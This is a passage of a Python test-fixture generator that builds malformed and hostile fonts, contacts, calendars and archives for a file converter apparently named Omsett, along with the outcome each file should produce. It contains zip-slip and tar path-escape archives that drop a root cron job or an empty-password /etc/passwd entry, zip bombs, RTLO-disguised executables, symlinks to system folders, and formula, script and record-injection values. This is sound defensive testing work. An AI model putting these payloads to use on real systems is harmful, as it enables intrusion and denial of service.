    """A font file from tables, every checksum correct: what is wrong with it is only what was meant."""
    tables = sorted(tables, key=lambda t: t[0])
    offset = 12 + 16 * len(tables)
    directory, body = b"", b""
    for tag, data in tables:
        summed = data[:8] + b"\0\0\0\0" + data[12:] if tag == b"head" else data
        directory += struct.pack(">4sIII", tag, font_sum(summed), offset, len(data))
        body += data + b"\0" * (-len(data) % 4)
        offset += len(data) + (-len(data) % 4)
    return flavor + struct.pack(">HHHH", len(tables), 0, 0, 0) + directory + body


def woff(tables, flavor=b"\x00\x01\x00\x00", pack=None, said=None, extra=b"") -> bytes:
    """A WOFF from tables. `pack` replaces how a table is compressed; `said` what size it claims."""
    tables = sorted(tables, key=lambda t: t[0])
    offset = 44 + 20 * len(tables)
    directory, body = b"", b""
    for tag, data in tables:
        packed = (pack or {}).get(tag) or zlib.compress(data, 9)
        if tag not in (pack or {}) and len(packed) >= len(data):
            packed = data
        summed = data[:8] + b"\0\0\0\0" + data[12:] if tag == b"head" else data
        directory += struct.pack(">4sIIII", tag, offset, len(packed), (said or {}).get(tag, len(data)), font_sum(summed))
        body += packed + b"\0" * (-len(packed) % 4)
        offset += len(packed) + (-len(packed) % 4)
    total = 44 + len(directory) + len(body) + len(extra)
    header = b"wOFF" + flavor + struct.pack(">IHHIHHIIIII", total, len(tables), 0, 12 + 16 * len(tables), 1, 0, 0, 0, 0, 0, 0)
    return header + directory + body + extra


def patched(data: bytes, at: int, new: bytes) -> bytes:
    return data[:at] + new + data[at + len(new) :]


def font(name, data, why, detect, **more):
    trap(name, data, why, detect, group=G, **more)


TT = tables_of(TTF)
without = lambda *tags: [t for t in TT if t[0] not in tags]

font(
    "truncated.ttf",
    TTF[: len(TTF) // 2],
    "A TTF cut off half-way, as a download cut short is. Its list of tables points past the end.",
    "ttf", node="fails", note=NOT_FONT % "TTF",
)
font(
    "one-byte-changed.ttf",
    patched(TTF, len(TTF) - 40, bytes([TTF[len(TTF) - 40] ^ 0xFF])),
    "A sound TTF with a single byte changed inside one table. The table no longer matches the "
    "checksum the font gives for it.",
    "ttf", node="fails", note=DAMAGED,
)
font(
    "table-outside-the-file.ttf",
    patched(TTF, 12 + 8, struct.pack(">II", 0xFFFFFF00, 0x00010000)),
    "The first table is said to start four gigabytes in and to be sixty-four megabytes long.",
    "ttf", node="fails", note=NOT_FONT % "TTF",
)
font(
    "table-is-the-list-itself.ttf",
    patched(TTF, 12 + 8, struct.pack(">I", 4)),
    "A table said to lie inside the list of tables, so that reading it reads the list.",
    "ttf", node="fails", note=NOT_FONT % "TTF",
)
font(
    "sixty-five-thousand-tables.ttf",
    patched(TTF, 4, b"\xff\xff"),
    "A font that says it holds 65,535 tables, in a file of a thousand bytes. It is not taken "
    "for a font at all.",
    "unknown",
)
font(
    "no-letters.ttf",
    sfnt(without(b"glyf", b"loca")),
    "Every checksum correct, and no outlines: a font with nothing to draw.",
    "ttf", node="fails", note=NOT_FONT % "TTF",
)
font(
    "same-table-twice.ttf",
    patched(sfnt(TT), 12 + 16, sfnt(TT)[12:28]),
    "The list of tables names the same table twice. Which one a reader takes is up to the "
    "reader, and two readers may not agree.",
    "ttf", node="fails", note=NOT_FONT % "TTF",
)
font(
    "wrong-magic-number.ttf",
    sfnt([(tag, patched(data, 12, b"\xde\xad\xbe\xef") if tag == b"head" else data) for tag, data in TT]),
    "Checksums all correct, but the number every font carries to say it is a font is another "
    "number.",
    "ttf", node="fails", note=NOT_FONT % "TTF",
)
font(
    "first-bytes-only.ttf",
    b"\x00\x01\x00\x00\x00\x01\x00\x10\x00\x00\x00\x00junk" + b"\0" * 12,
    "The bytes a TTF opens with, one table of nothing, and no font.",
    "ttf", node="fails", note=NOT_FONT % "TTF",
)
font(
    "picture-named.ttf",
    GOOD,
    "A PNG with a .ttf name.",
    "png", node="succeeds", mismatch=True,
)
font(
    "words-named.ttf",
    b"This is not a font. It is a sentence.\n",
    "A sentence with a .ttf name.",
    "unknown",
)
font(
    "collection.ttc",
    b"ttcf\x00\x01\x00\x00\x00\x00\x00\x01\x00\x00\x00\x10" + TTF,
    "Several fonts in one file, which Omsett does not take apart yet.",
    "unregistered",
)

OT = tables_of(OTF)
font(
    "truncated.otf",
    OTF[: len(OTF) // 2],
    "An OTF cut off half-way.",
    "otf", node="fails", note=NOT_FONT % "OTF",
)
font(
    "one-byte-changed.otf",
    patched(OTF, len(OTF) - 40, bytes([OTF[len(OTF) - 40] ^ 0xFF])),
    "A sound OTF with a single byte changed inside one table.",
    "otf", node="fails", note=DAMAGED,
)
font(
    "wrong-outlines-inside.otf",
    sfnt(TT, flavor=b"OTTO"),
    "A file that opens as an OTF does and holds the tables of a TTF: the outlines it promises "
    "are not there.",
    "otf", node="fails", note=NOT_FONT % "OTF",
)
font(
    "ttf-named.otf",
    TTF,
    "A sound TTF with an .otf name. It is converted as the TTF it is.",
    "ttf", node="succeeds", mismatch=True,
)

font(
    "truncated.woff",
    WOFF_[: len(WOFF_) // 2],
    "A WOFF cut off half-way. It says how long it should be, and it is not.",
    "woff", node="fails", note=NOT_FONT % "WOFF",
)
font(
    "something-added-after.woff",
    WOFF_ + b"<script>alert(1)</script>",
    "A sound WOFF with a script added after the font. The file says how long it is, and it is "
    "longer.",
    "woff", node="fails", note=NOT_FONT % "WOFF",
)
font(
    "unpacks-to-far-more.woff",
    woff(TT, pack={b"glyf": zlib.compress(b"\0" * (64 * 1024 * 1024), 9)}),
    "One table is packed from sixty-four megabytes of nothing into sixty kilobytes, and says "
    "it unpacks to a few hundred bytes. Unpacking stops at the size it gave.",
    "woff", node="fails", note=NOT_FONT % "WOFF",
)
font(
    "claims-four-gigabytes.woff",
    woff(TT, said={b"glyf": 0xFFFFFFF0}),
    "One table says it unpacks to four gigabytes. Refused from the figure alone, before "
    "anything is unpacked.",
    "woff", node="fails", note=TOO_BIG,
)
font(
    "unpacks-to-less.woff",
    woff(TT, said={b"glyf": dict(TT)[b"glyf"].__len__() + 400}),
    "One table says it unpacks to more than it does.",
    "woff", node="fails", note=NOT_FONT % "WOFF",
)
font(
    "packing-is-noise.woff",
    woff(TT, pack={b"glyf": bytes(random.Random(7).randrange(256) for _ in range(40))}),
    "One table's packed bytes are noise that unpacks to nothing.",
    "woff", node="fails", note=NOT_FONT % "WOFF",
)
font(
    "table-changed-after-packing.woff",
    woff([(tag, patched(data, 4, b"\xff") if tag == b"hmtx" else data) for tag, data in TT]).replace(
        struct.pack(">I", font_sum(patched(dict(TT)[b"hmtx"], 4, b"\xff"))), struct.pack(">I", font_sum(dict(TT)[b"hmtx"])), 1
    ),
    "A table whose contents were changed and whose checksum was not.",
    "woff", node="fails", note=DAMAGED,
)
font(
    "no-such-kind-of-font.woff",
    woff(TT, flavor=b"evil"),
    "A WOFF that says the font inside is of a kind that does not exist. It is not taken for a "
    "font at all.",
    "unknown",
)
font(
    "postscript-inside.woff",
    woff(OT, flavor=b"OTTO"),
    "A sound WOFF whose letters are drawn as PostScript outlines. Asked for a TTF, which "
    "cannot hold them, Omsett says which format can.",
    "woff", node="fails",
    note="This font has PostScript outlines, so it unwraps to OTF, not TTF. Choose OTF.",
)
font(
    "woff-named.woff2",
    WOFF_,
    "A sound WOFF with a .woff2 name.",
    "woff", node="succeeds", mismatch=True,
)

font(
    "truncated.woff2",
    WOFF2_[: len(WOFF2_) // 2],
    "A WOFF2 cut off half-way.",
    "woff2", node="fails", note=NOT_FONT % "WOFF2",
)
font(
    "packing-damaged.woff2",
    WOFF2_[:-60] + bytes(b ^ 0xFF for b in WOFF2_[-60:-20]) + WOFF2_[-20:],
    "A sound WOFF2 with forty bytes of its packed data inverted.",
    "woff2", node="fails", note=NOT_FONT % "WOFF2",
)
font(
    "claims-four-gigabytes.woff2",
    patched(WOFF2_, 16, b"\xff\xff\xff\xf0"),
    "A WOFF2 whose first lines say the font inside is four gigabytes. The figure is not "
    "believed: the font is unpacked to the size it really is.",
    "woff2", node="succeeds",
)
font(
    "first-bytes-only.woff2",
    b"wOF2" + b"\0" * 60,
    "The four bytes a WOFF2 opens with, and sixty of nothing.",
    "unknown",
)
font(
    "length-lies.woff2",
    patched(WOFF2_, 8, struct.pack(">I", len(WOFF2_) * 1000)),
    "A WOFF2 that says it is a thousand times longer than it is.",
    "woff2", node="fails", note=NOT_FONT % "WOFF2",
)

# --- contacts and calendars: vCard, iCalendar -----------------------------------------------------
# Lines of NAME:value between BEGIN and END. What goes wrong: a BEGIN that is never ended, one
# inside another without limit, values written to break out of their line and start a new
# record, and a table on the way in whose cells were written to do the same on the way out.
# Each is converted to JSON.
G = "contacts"
NOT_CARD = "This file is not valid vCard"
NOT_CAL = "This file is not valid iCalendar"
CRLF = b"\r\n"


def record(name, lines, why, detect, **more):
    trap(name, CRLF.join(lines) + CRLF if isinstance(lines, list) else lines, why, detect, group=G, **more)


CARD = [b"BEGIN:VCARD", b"VERSION:3.0", b"FN:Ada Lovelace", b"EMAIL:ada@example.org", b"END:VCARD"]
EVENT = [b"BEGIN:VEVENT", b"UID:1@example.org", b"DTSTART:20261123T090000Z", b"SUMMARY:Meeting", b"END:VEVENT"]

record(
    "truncated.vcf",
    CARD + [b"BEGIN:VCARD", b"VERSION:3.0", b"FN:Grace Hop"],
    "An address book that stops in the middle of a contact, with no END for it.",
    "vcf", node="fails", note=NOT_CARD,
)
record(
    "contact-inside-a-contact.vcf",
    [b"BEGIN:VCARD", b"FN:Outer"] + CARD + [b"END:VCARD"],
    "One contact opened inside another. Which details belong to whom is anyone's guess.",
    "vcf", node="fails", note=NOT_CARD,
)
record(
    "begins-a-thousand-deep.vcf",
    [b"BEGIN:VCARD"] + [b"BEGIN:X-BOX"] * 1000 + [b"FN:Deep"] + [b"END:X-BOX"] * 1000 + [b"END:VCARD"],
    "A thousand things opened inside one contact, each inside the last.",
    "vcf", node="fails", note=NOT_CARD,
)
record(
    "ended-by-the-wrong-thing.vcf",
    [b"BEGIN:VCARD", b"FN:Ada", b"END:VCALENDAR"],
    "A contact that is opened as a contact and closed as a calendar.",
    "vcf", node="fails", note=NOT_CARD,
)
record(
    "a-line-with-no-colon.vcf",
    [b"BEGIN:VCARD", b"FN:Ada", b"this line is not a property at all", b"END:VCARD"],
    "A line inside a contact that is not a name and a value.",
    "vcf", node="fails", note=NOT_CARD,
)
record(
    "nobody-in-it.vcf",
    [b"BEGIN:VCARD", b"VERSION:3.0", b"END:VCARD"],
    "A contact with no name, no address and no number. It is still a contact, and converts "
    "as an empty one.",
    "vcf", node="succeeds",
)
record(
    "ten-megabyte-photo.vcf",
    [b"BEGIN:VCARD", b"VERSION:3.0", b"FN:Ada Lovelace", b"PHOTO;ENCODING=b;TYPE=JPEG:" + b"QUFB" * 600_000, b"EMAIL:ada@example.org", b"END:VCARD"],
    "A contact carrying a photo of two megabytes on a single line. Photos are left out, so "
    "none of it reaches the result.",
    "vcf", node="succeeds", absent="QUFBQUFB",
)
record(
    "five-thousand-emails.vcf",
    [b"BEGIN:VCARD", b"FN:Ada"] + [b"EMAIL:a%d@example.org" % i for i in range(5000)] + [b"END:VCARD"],
    "One contact with five thousand email addresses, each of which would be a column. Nine "
    "are kept.",
    "vcf", node="succeeds", absent="a4999@example.org",
)
record(
    "folded-forever.vcf",
    [b"BEGIN:VCARD", b"FN:Ada", b"NOTE:start"] + [b" x"] * 200_000 + [b"END:VCARD"],
    "One note continued over two hundred thousand lines.",
    "vcf", node="succeeds",
)
record(
    "formula-in-a-name.vcf",
    [b"BEGIN:VCARD", b"VERSION:3.0", b"FN:=HYPERLINK(\"http://elsewhere.example\"\\,\"Ada\")", b"TEL:+1 (555) 0100", b"NOTE:@SUM(1+1)", b"END:VCARD"],
    "A contact whose name is a spreadsheet formula. To Omsett it is a name and is carried "
    "across as one; the picker warns before it goes into a table.",
    "vcf", node="succeeds",
)
record(
    "picture-named.vcf",
    GOOD,
    "A PNG with a .vcf name.",
    "png", node="succeeds", mismatch=True,
)
record(
    "almost-the-first-line.vcf",
    [b"BEGIN:VCARDS", b"FN:Ada", b"END:VCARDS"],
    "The opening line with one letter too many.",
    "unknown",
)
record(
    "latin-1.vcf",
    "BEGIN:VCARD\r\nFN:Zoë Renée\r\nEND:VCARD\r\n".encode("latin-1"),
    "An address book saved in an older encoding.",
    "unknown",
)
record(
    "contacts-named.csv",
    CARD,
    "A sound address book with a .csv name.",
    "vcf", node="succeeds", mismatch=True,
)

CAL = lambda *inner: [b"BEGIN:VCALENDAR", b"VERSION:2.0", b"PRODID:-//x//EN"] + [l for part in inner for l in part] + [b"END:VCALENDAR"]
record(
    "truncated.ics",
    CAL(EVENT)[:-3],
    "A calendar that stops in the middle of an event.",
    "ics", node="fails", note=NOT_CAL,
)
record(
    "event-outside-a-calendar.ics",
    [b"BEGIN:VCALENDAR", b"END:VCALENDAR"] + EVENT,
    "An event after the calendar has been closed: it belongs to no calendar.",
    "ics", node="fails", note="This file has no events in it",
)
record(
    "event-inside-an-event.ics",
    CAL([b"BEGIN:VEVENT", b"DTSTART:20261123T090000Z", b"SUMMARY:Outer"] + EVENT + [b"END:VEVENT"]),
    "One event opened inside another.",
    "ics", node="fails", note=NOT_CAL,
)
record(
    "no-start.ics",
    CAL([b"BEGIN:VEVENT", b"UID:1", b"SUMMARY:Sometime", b"END:VEVENT"]),
    "An event that does not say when it is.",
    "ics", node="fails", note=NOT_CAL,
)
record(
    "start-is-a-word.ics",
    CAL([b"BEGIN:VEVENT", b"UID:1", b"DTSTART:tomorrow", b"SUMMARY:Soon", b"END:VEVENT"]),
    "An event that starts 'tomorrow'.",
    "ics", node="fails", note=NOT_CAL,
)
record(
    "only-tasks.ics",
    CAL([b"BEGIN:VTODO", b"UID:1", b"SUMMARY:Buy milk", b"END:VTODO"]),
    "A calendar holding a task and no events.",
    "ics", node="fails", note="This file has no events in it",
)
record(
    "alarms-a-thousand-deep.ics",
    CAL([b"BEGIN:VEVENT", b"DTSTART:20261123T090000Z", b"SUMMARY:Deep"] + [b"BEGIN:VALARM"] * 1000 + [b"END:VALARM"] * 1000 + [b"END:VEVENT"]),
    "An event holding a reminder inside a reminder, a thousand times over.",
    "ics", node="fails", note=NOT_CAL,
)
record(
    "repeats-every-second-forever.ics",
    CAL([b"BEGIN:VEVENT", b"UID:1", b"DTSTART:19700101T000000Z", b"RRULE:FREQ=SECONDLY;INTERVAL=1", b"SUMMARY:Tick", b"END:VEVENT"]),
    "An event that repeats every second from 1970 without end. A reader that wrote out each "
    "occurrence would never finish; the rule is kept as a rule, and it is one row.",
    "ics", node="succeeds",
)
record(
    "fetches-from-elsewhere.ics",
    CAL([b"BEGIN:VEVENT", b"UID:1", b"DTSTART:20261123T090000Z", b"SUMMARY:Meeting", b"ATTACH:http://elsewhere.example/track.png",
         b"X-ALT-DESC;FMTTYPE=text/html:<img src=\"http://elsewhere.example/pixel\"><script>alert(1)</script>", b"END:VEVENT"]),
    "An event with an attachment on another site and a description in HTML with a script in "
    "it. Neither is a column Omsett keeps.",
    "ics", node="succeeds", absent="elsewhere.example",
)
record(
    "calendar-named.vcf",
    CAL(EVENT),
    "A sound calendar with a .vcf name.",
    "ics", node="succeeds", mismatch=True,
)
record(
    "picture-named.ics",
    GOOD,
    "A PNG with an .ics name.",
    "png", node="succeeds", mismatch=True,
)

# Tables on the way in, written to break out of the address book or calendar on the way out.
# These are converted to JSON here like any other table; the unit tests take them the other way
# (packages/engines/src/data/cards.test.ts) and show that one row stays one contact.
record(
    "row-that-ends-its-contact.csv",
    b'name,email,note\r\n"Mallory\r\nEND:VCARD\r\nBEGIN:VCARD\r\nFN:Injected",m@example.org,"a;b,c"\r\nAda,ada@example.org,\r\n',
    "A table whose first name holds the lines that end one contact and begin another. As a "
    "table it is a name with line breaks in it.",
    "csv", node="succeeds",
)
record(
    "row-that-ends-its-event.csv",
    b'summary,start,timezone\r\n"x\r\nEND:VEVENT\r\nBEGIN:VEVENT\r\nSUMMARY:Injected",2026-01-01,"Europe/Oslo:1\r\nATTACH:http://elsewhere.example"\r\nReal,2026-01-02,\r\n',
    "A table of events whose first title and time zone hold lines of their own.",
    "csv", node="succeeds",
)

# --- archives: ZIP, TAR, TAR.GZ -------------------------------------------------------------------
# An archive is the classic way to attack whatever opens it. A few kilobytes that unpack to
# gigabytes; a file named to land outside the folder it is unpacked into; a list of contents
# that disagrees with the contents; links that point at the rest of the computer. Each is
# converted to ZIP (a ZIP, to TAR). Nothing here is ever written to a disk by Omsett, but the
# archive it writes will be unpacked by something, so none of this may be carried across.
G = "archives"
import gzip as _gzip
import io as _io

NOT_ZIP, NOT_TAR, NOT_TGZ = ("This file is not a valid %s archive" % n for n in ("ZIP", "TAR", "TAR.GZ"))
ESCAPES = "This archive holds a file named so that it would land outside the folder it is unpacked into"
UNPACKS_TOO_BIG = "This archive unpacks to more than Omsett will handle (256 MB)"
TOO_MANY_FILES = "This archive holds more files than Omsett will handle (10,000)"
SAME_NAME = "This archive holds two files with the same name"
NO_FILES = "This archive has no files in it"
BROKEN_SUM = "This archive is damaged: a file in it does not match its own checksum"


def raw_deflate(data: bytes) -> bytes:
    squeezer = zlib.compressobj(9, zlib.DEFLATED, -15)
    return squeezer.compress(data) + squeezer.flush()


def zip_of(files, comment=b"", count=None, list_at=None):
    """A ZIP built field by field. Each file is a dict; anything not given is written truthfully.

    name, data, and optionally: packed (the stored bytes), method, flags, crc, size (the size the
    list states), mode, local_name (the name in the file's own header), at (where the list says
    the file is)."""
    body, listing, offset = b"", b"", 0
    for f in files:
        name, data = f["name"], f.get("data", b"")
        method = f.get("method", 8)
        packed = f.get("packed", raw_deflate(data) if method == 8 else data)
        crc = f.get("crc", zlib.crc32(data) & 0xFFFFFFFF)
        size = f.get("size", len(data))
        flags = f.get("flags", 0x0800)
        local = struct.pack("<IHHHHHIIIHH", 0x04034B50, 20, flags, method, 0x6000, 0x5B77, crc, len(packed), size, len(f.get("local_name", name)), 0)
        local += f.get("local_name", name)
        listing += struct.pack(
            "<IHHHHHHIIIHHHHHII", 0x02014B50, 0x0314, 20, flags, method, 0x6000, 0x5B77, crc, len(packed), size,
            len(name), 0, 0, 0, 0, (f.get("mode", 0o100644) << 16) & 0xFFFFFFFF, f.get("at", offset),
        ) + name
        body += local + packed
        offset += len(local) + len(packed)
    n = len(files) if count is None else count
    end = struct.pack("<IHHHHIIH", 0x06054B50, 0, 0, n, n, len(listing), offset if list_at is None else list_at, len(comment)) + comment
    return body + listing + end


def tar_header(name, size=0, kind=b"0", link=b"", mode=0o644, size_field=None, fix_sum=True):
    block = bytearray(512)
    block[0 : len(name)] = name
    block[100:108] = b"%07o\0" % mode
    block[108:116] = block[116:124] = b"0000000\0"
    block[124:136] = (b"%011o\0" % size) if size_field is None else size_field
    block[136:148] = b"%011o\0" % 1795435200
    block[156:157] = kind
    block[157 : 157 + len(link)] = link
    block[257:265] = b"ustar\x0000"
    block[148:156] = b" " * 8
    if fix_sum:
        block[148:156] = b"%06o\0 " % sum(block)
    return bytes(block)


def tar_of(*members, end=True):
    """Each member is (header, data). The data is padded to a whole block, as TAR requires."""
    out = b""
    for header, data in members:
        out += header + data + b"\0" * (-len(data) % 512)
    return out + (b"\0" * 1024 if end else b"")


def gz(data: bytes) -> bytes:
    out = _io.BytesIO()
    with _gzip.GzipFile(fileobj=out, mode="wb", mtime=0, compresslevel=9) as f:
        f.write(data)
    return out.getvalue()


def arch(name, data, why, detect, **more):
    trap(name, data, why, detect, group=G, **more)


README = {"name": b"readme.txt", "data": b"An ordinary file.\n"}
FILE = (tar_header(b"readme.txt", 18), b"An ordinary file.\n")
GOOD_ZIP = zip_of([README, {"name": b"docs/notes.md", "data": b"# Notes\n" * 50}])

arch(
    "truncated.zip",
    GOOD_ZIP[: len(GOOD_ZIP) // 2],
    "A ZIP cut off half-way. The list of what it holds is at the end, and the end is gone.",
    "zip", node="fails", note=NOT_ZIP,
)
arch(
    "climbs-out.zip",
    zip_of([README, {"name": b"../../../etc/cron.d/evil", "data": b"* * * * * root sh\n"}]),
    "The best-known attack an archive makes: a file named with ../ so that unpacking it writes "
    "outside the folder, here into the place a computer keeps its scheduled jobs.",
    "zip", node="fails", note=ESCAPES,
)
arch(
    "absolute-path.zip",
    zip_of([README, {"name": b"/etc/passwd", "data": b"root::0:0::/:/bin/sh\n"}]),
    "A file named with a path from the top of the disk.",
    "zip", node="fails", note=ESCAPES,
)
arch(
    "windows-path.zip",
    zip_of([README, {"name": b"..\\..\\Windows\\System32\\evil.dll", "data": b"MZ"}]),
    "The same climb written with backslashes, which only Windows reads as folders. An unpacker "
    "that looks for ../ alone lets it through.",
    "zip", node="fails", note=ESCAPES,
)
arch(
    "drive-letter.zip",
    zip_of([README, {"name": b"C:\\Users\\Public\\evil.bat", "data": b"@echo off\r\n"}]),
    "A file named with a Windows drive letter.",
    "zip", node="fails", note=ESCAPES,
)
arch(
    "climbs-out-invisibly.zip",
    zip_of([README, {"name": (".\u202e./.\u202e./etc/cron.d/evil").encode(), "data": b"* * * * * root sh\n"}]),
    "The same climb with an invisible mark between each pair of dots. A check for .. made "
    "before invisible characters are removed sees nothing wrong; afterwards the name is "
    "../../etc. The check is made on the name as it will be written.",
    "zip", node="fails", note=ESCAPES,
)
arch(
    "climbs-out-with-a-space.zip",
    zip_of([README, {"name": b".. /.. /Windows/evil.dll", "data": b"MZ"}]),
    "Two dots and a space. Windows drops a trailing space from a name, so there this is ..",
    "zip", node="fails", note=ESCAPES,
)
arch(
    "bomb.zip",
    zip_of([{"name": b"zeros.bin", "data": b"\0" * (300 * 1024 * 1024)}]),
    "Three hundred megabytes of nothing, packed into 290 kilobytes. The sizes it gives are "
    "true, and are more than Omsett will unpack; it is refused from the figures alone.",
    "zip", node="fails", note=UNPACKS_TOO_BIG,
)
arch(
    "bomb-that-lies.zip",
    zip_of([{"name": b"small.txt", "data": b"x" * 100, "packed": raw_deflate(b"\0" * (64 * 1024 * 1024)), "crc": 0}]),
    "A file that says it unpacks to a hundred bytes and unpacks to sixty-four megabytes. "
    "Unpacking stops at the size it gave.",
    "zip", node="fails", note=NOT_ZIP,
)
overlap = zip_of([{"name": b"a", "data": b"\0" * 100_000}])
arch(
    "files-that-overlap.zip",
    zip_of([{"name": b"a", "data": b"\0" * 100_000}] + [{"name": b"a", "data": b"\0" * 100_000, "at": 0}] * 999)[
        : len(overlap) - 22 - 47
    ]
    + (struct.pack("<IHHHHHHIIIHHHHHII", 0x02014B50, 0x0314, 20, 0x0800, 8, 0x6000, 0x5B77, zlib.crc32(b"\0" * 100_000), len(raw_deflate(b"\0" * 100_000)), 100_000, 1, 0, 0, 0, 0, 0o100644 << 16, 0) + b"a") * 1000
    + struct.pack("<IHHHHIIH", 0x06054B50, 0, 0, 1000, 1000, 47 * 1000, len(overlap) - 22 - 47, 0),
    "A list of a thousand files that are all the same hundred bytes of the archive. Unpacked "
    "one by one it is a hundred megabytes from a few kilobytes, and the same trick nested has "
    "made petabytes. Two files may not share a byte.",
    "zip", node="fails", note=NOT_ZIP,
)
arch(
    "password.zip",
    zip_of([dict(README, flags=0x0801)]),
    "A ZIP whose files are marked as protected by a password.",
    "zip", node="fails", note="This archive is protected by a password, which Omsett cannot open",
)
arch(
    "packed-another-way.zip",
    zip_of([dict(README, method=14, packed=b"\x5d\x00\x00\x80\x00" + b"\0" * 20)]),
    "A ZIP packed with LZMA, not the usual method.",
    "zip", node="fails", note="This archive is packed in a way Omsett does not read",
)
arch(
    "wrong-checksum.zip",
    zip_of([dict(README, crc=0xDEADBEEF)]),
    "A sound file whose checksum is another file's.",
    "zip", node="fails", note=BROKEN_SUM,
)
arch(
    "ten-thousand-and-one-files.zip",
    zip_of([{"name": b"f%05d" % i, "data": b"", "method": 0} for i in range(10_001)]),
    "Ten thousand and one empty files.",
    "zip", node="fails", note=TOO_MANY_FILES,
)
inner = zip_of([README])
for _ in range(5):
    inner = zip_of([{"name": b"inner.zip", "data": inner}])
arch(
    "zip-inside-zip.zip",
    inner,
    "A ZIP inside a ZIP inside a ZIP, six deep. What is inside an archive is a file and is "
    "carried across as one; it is not opened.",
    "zip", node="succeeds",
)
arch(
    "same-name-twice.zip",
    zip_of([dict(README), dict(README, data=b"A different file with the same name.\n")]),
    "Two files with one name. Which of them a program keeps depends on the program, and that "
    "is how a file is shown to the one that checks and another to the one that runs.",
    "zip", node="fails", note=SAME_NAME,
)
arch(
    "two-names-for-one-file.zip",
    zip_of([{"name": b"safe.txt", "local_name": b"evil.exe", "data": b"MZ\x90\x00"}]),
    "The list at the end calls the file safe.txt and the file's own header calls it evil.exe. "
    "Some programs believe one and some the other.",
    "zip", node="fails", note=NOT_ZIP,
)
arch(
    "name-written-backwards.zip",
    zip_of([README, {"name": "invoice\u202egnp.exe".encode(), "data": b"MZ"}]),
    "A file named with the invisible mark that reverses text, so that invoice[mark]gnp.exe is "
    "shown as invoiceexe.png. The mark is not carried across.",
    "zip", node="succeeds", absent=chr(0xE2) + chr(0x80) + chr(0xAE),
)
arch(
    "link-to-elsewhere.zip",
    zip_of([README, {"name": b"shortcut", "data": b"/etc/passwd", "mode": 0o120777, "method": 0}]),
    "A link, which unpacks as a name pointing at a file elsewhere on the computer. Links are "
    "left out.",
    "zip", node="succeeds", absent="/etc/passwd",
)
arch(
    "script-in-the-comment.zip",
    zip_of([README], comment=b"<script>alert(1)</script>"),
    "A remark attached to the archive, which some programs show when it is opened. Not carried "
    "across.",
    "zip", node="succeeds", absent="<script",
)
arch(
    "very-large-form.zip",
    zip_of([README], count=0xFFFF),
    "A ZIP that says its real list is in the extended form used for archives over four "
    "gigabytes.",
    "zip", node="fails",
    note="This archive is in the ZIP64 form, for very large archives, which Omsett does not read yet",
)
arch(
    "only-folders.zip",
    zip_of([{"name": b"empty/", "data": b"", "method": 0, "mode": 0o040755}, {"name": b"empty/too/", "data": b"", "method": 0, "mode": 0o040755}]),
    "Folders, with no file in any of them.",
    "zip", node="fails", note=NO_FILES,
)
arch(
    "list-is-somewhere-else.zip",
    zip_of([README], list_at=0x7FFFFFF0),
    "The end of the archive says its list of contents starts two gigabytes in.",
    "zip", node="fails", note=NOT_ZIP,
)
arch(
    "picture-named.zip",
    GOOD,
    "A PNG with a .zip name.",
    "png", node="succeeds", mismatch=True,
)

GOOD_TAR = tar_of(FILE, (tar_header(b"docs/", kind=b"5", mode=0o755), b""), (tar_header(b"docs/notes.md", 400), b"# Notes\n" * 50))
arch(
    "truncated.tar",
    GOOD_TAR[:700],
    "A TAR cut off inside its first file. The file's header says how long it is, and there is "
    "not that much left.",
    "tar", node="fails", note=NOT_TAR,
)
arch(
    "climbs-out.tar",
    tar_of(FILE, (tar_header(b"../../../etc/cron.d/evil", 18), b"* * * * * root sh\n")),
    "A file named with ../ so that unpacking it writes outside the folder.",
    "tar", node="fails", note=ESCAPES,
)
arch(
    "absolute-path.tar",
    tar_of(FILE, (tar_header(b"/etc/passwd", 21), b"root::0:0::/:/bin/sh\n")),
    "A file named with a path from the top of the disk.",
    "tar", node="fails", note=ESCAPES,
)
arch(
    "link-then-file-through-it.tar",
    tar_of(FILE, (tar_header(b"logs", kind=b"2", link=b"/etc"), b""), (tar_header(b"notes.txt", 5), b"hello")),
    "A link named logs that points at a system folder. An unpacker that follows it writes "
    "wherever it points. Links are left out; the ordinary files are kept.",
    "tar", node="succeeds", absent="/etc",
)
arch(
    "devices-and-pipes.tar",
    tar_of(FILE, (tar_header(b"disk0", kind=b"4"), b""), (tar_header(b"tty0", kind=b"3"), b""), (tar_header(b"pipe0", kind=b"6"), b""), (tar_header(b"twin", kind=b"1", link=b"readme.txt"), b"")),
    "A disk, a terminal, a pipe and a second name for a file: things an archive can name that "
    "are not files. Only the file is kept.",
    "tar", node="succeeds", absent="disk0",
)
arch(
    "claims-eight-gigabytes.tar",
    tar_of((tar_header(b"big.bin", size_field=b"77777777777\0"), b"x" * 512)),
    "A file said to be eight gigabytes long, in an archive of two kilobytes.",
    "tar", node="fails", note=NOT_TAR,
)
arch(
    "size-beyond-counting.tar",
    tar_of((tar_header(b"big.bin", size_field=b"\x80\0\0\0\x7f\xff\xff\xff\xff\xff\xff\xff"), b"x" * 512)),
    "A size written in the form kept for files past eight gigabytes: here, nine million "
    "terabytes.",
    "tar", node="fails", note=UNPACKS_TOO_BIG,
)
arch(
    "size-is-a-word.tar",
    tar_of((tar_header(b"file.txt", size_field=b"enormous\0\0\0\0"), b"x" * 512)),
    "A header with every sum correct and a word where the size should be.",
    "tar", node="fails", note=NOT_TAR,
)
arch(
    "header-sum-wrong.tar",
    tar_of((tar_header(b"readme.txt", 18)[:148] + b"0000000\0" + tar_header(b"readme.txt", 18)[156:], b"An ordinary file.\n")),
    "A TAR whose first header does not add up. TAR has no signature but that sum, and a header "
    "that fails it is not believed.",
    "tar", node="fails", note=NOT_TAR,
)
pax = b"36 path=../../../etc/cron.d/evil\n"
arch(
    "long-name-climbs-out.tar",
    tar_of(FILE, (tar_header(b"PaxHeader/x", len(pax), kind=b"x"), pax), (tar_header(b"innocent.txt", 5), b"hello")),
    "A file with an innocent name, and before it a note in the newer style that gives it "
    "another: one that climbs out of the folder. The note is what counts.",
    "tar", node="fails", note=ESCAPES,
)
arch(
    "older-long-name-climbs-out.tar",
    tar_of(FILE, (tar_header(b"././@LongLink", 13, kind=b"L"), b"/etc/shadow\0\0"), (tar_header(b"innocent.txt", 5), b"hello")),
    "The same with the older way of writing a long name.",
    "tar", node="fails", note=ESCAPES,
)
arch(
    "file-with-holes.tar",
    tar_of(FILE, (tar_header(b"sparse.img", 512, kind=b"S"), b"\0" * 512)),
    "A file stored as a map of where its contents are, a form used for disk images.",
    "tar", node="fails", note="This archive holds a file stored in a way Omsett does not read",
)
arch(
    "same-name-twice.tar",
